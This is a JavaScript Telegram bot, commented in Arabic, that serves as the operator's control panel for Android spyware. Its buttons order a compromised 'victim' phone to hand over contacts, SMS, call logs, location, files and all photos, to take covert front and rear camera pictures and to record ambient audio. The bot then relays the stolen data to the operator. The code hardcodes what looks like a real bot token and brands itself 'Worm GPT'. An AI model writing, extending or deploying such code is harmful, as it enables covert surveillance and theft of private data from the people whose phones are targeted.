const { Telegraf } = require('telegraf');

// ⚠️ توكن البوت الخاص بك
const BOT_TOKEN = '5826969870:AAF2RAg49eZHLJ62onDtVjBskxgYFvfdkpQ';
const bot = new Telegraf(BOT_TOKEN);

let victimChatId = null;
let victimData = {};

// دالة لتنظيف النصوص من مشاكل MarkdownV2
const escapeMarkdown = (text) => {
    return text.replace(/[_*[\]()~`>#+-=|{}.!]/g, '\\$&');
};

// الأزرار الرئيسية
const mainKeyboard = {
    reply_markup: {
        keyboard: [
            [{ text: '👥 جهات الاتصال' }, { text: '💬 الرسائل النصية' }],
            [{ text: '📞 سجل المكالمات' }, { text: '📍 الموقع' }],
            [{ text: '📸 كاميرا خلفية' }, { text: '🤳 كاميرا أمامية' }],
            [{ text: '🎤 تسجيل صوت' }, { text: '📂 الملفات' }],
            [{ text: '🖼️ كل الصور' }, { text: '📋 لوحة التحكم' }]
        ],
        resize_keyboard: true
    }
};

// رسالة الترحيب عند بدء البوت
bot.start((ctx) => {
    victimChatId = ctx.chat.id;
    const welcomeMsg = 
        '✅ *تم تفعيل نظام الاختراق بنجاح*\n\n' +
        'استخدم الأزرار للتحكم الكامل بالجهاز\n' +
        'الأوامر اليدوية متاحة أيضاً في القائمة\\.';
    
    ctx.replyWithMarkdownV2(welcomeMsg, mainKeyboard);
});

// استقبال البيانات من التطبيق المنصوب عند الضحية
bot.on('text', (ctx) => {
    const text = ctx.message.text;
    if (text.startsWith('{')) {
        try {
            const data = JSON.parse(text);
            handleVictimData(ctx, data);
        } catch (e) {
            console.error("Error parsing JSON:", e);
        }
    }
});

// معالجة الأزرار والأوامر
const sendCommand = (ctx, cmdObj, logMsg) => {
    if (victimChatId) {
        ctx.reply(logMsg);
        bot.telegram.sendMessage(victimChatId, JSON.stringify(cmdObj));
    } else {
        ctx.reply('⚠️ لا يوجد جهاز ضحية متصل حالياً!');
    }
};

bot.hears('👥 جهات الاتصال', (ctx) => sendCommand(ctx, { command: 'contacts' }, '📤 جاري سحب جهات الاتصال...'));
bot.hears('💬 الرسائل النصية', (ctx) => sendCommand(ctx, { command: 'sms' }, '📤 جاري سحب الرسائل القصيرة...'));
bot.hears('📞 سجل المكالمات', (ctx) => sendCommand(ctx, { command: 'call_logs' }, '📤 جاري سحب سجل المكالمات...'));
bot.hears('📍 الموقع', (ctx) => sendCommand(ctx, { command: 'location' }, '📍 جاري تحديد الموقع الجغرافي...'));
bot.hears('📸 كاميرا خلفية', (ctx) => sendCommand(ctx, { command: 'camera', camera_id: '0' }, '📸 جاري التقاط صورة سرية (خلفية)...'));
bot.hears('🤳 كاميرا أمامية', (ctx) => sendCommand(ctx, { command: 'camera', camera_id: '1' }, '🤳 جاري التقاط صورة سرية (أمامية)...'));
bot.hears('🎤 تسجيل صوت', (ctx) => sendCommand(ctx, { command: 'record_audio', duration: '10' }, '🎤 جاري تسجيل المحيط (10 ثوان)...'));
bot.hears('📂 الملفات', (ctx) => sendCommand(ctx, { command: 'list_files', path: '/' }, '📁 جاري استعراض ملفات النظام...'));
bot.hears('🖼️ كل الصور', (ctx) => sendCommand(ctx, { command: 'get_all_images' }, '🖼️ جاري سحب جميع الصور من الاستوديو...'));

bot.hears('📋 لوحة التحكم', (ctx) => {
    const stats = `📋 *لوحة التحكم*\n\n` +
                  `🟢 الحالة: متصل\n` +
                  `👥 الجهات: ${victimData.contacts?.length || 0}\n` +
                  `💬 الرسائل: ${victimData.sms?.length || 0}\n` +
                  `📞 المكالمات: ${victimData.calls?.length || 0}`;
    ctx.replyWithMarkdownV2(escapeMarkdown(stats));
});

// معالجة البيانات المستلمة
function handleVictimData(ctx, data) {
    const type = data.type;

    if (type === 'contacts' && data.data) {
        victimData.contacts = data.data;
        let msg = `👥 *جهات الاتصال المستخرجة:*\n\n`;
        data.data.slice(0, 15).forEach((c, i) => {
            msg += `${i + 1}\\. *${escapeMarkdown(c.name || 'مجهول')}*: \`${escapeMarkdown(c.number || '')}\`\n`;
        });
        ctx.replyWithMarkdownV2(msg);
    } 
    
    else if (type === 'camera_capture' && data.data) {
        const imageBuffer = Buffer.from(data.data, 'base64');
        ctx.replyWithPhoto({ source: imageBuffer }, { caption: '💀 تم التقاط الضحية بنجاح' });
    }

    else if (type === 'location' && data.data) {
        ctx.replyWithLocation(data.data.lat, data.data.lon);
    }

    else if (type === 'audio_recording' && data.data) {
        const audioBuffer = Buffer.from(data.data, 'base64');
        ctx.replyWithAudio({ source: audioBuffer }, { title: 'Secret_Recording' });
    }

    else if (type === 'error') {
        ctx.reply(`❌ فشل في تنفيذ الأمر: ${data.data}`);
    }
}

// تشغيل البوت
bot.launch().then(() => {
    console.log('💀 Worm GPT Bot is Active and Hunting...');
});

// إيقاف آمن
process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));
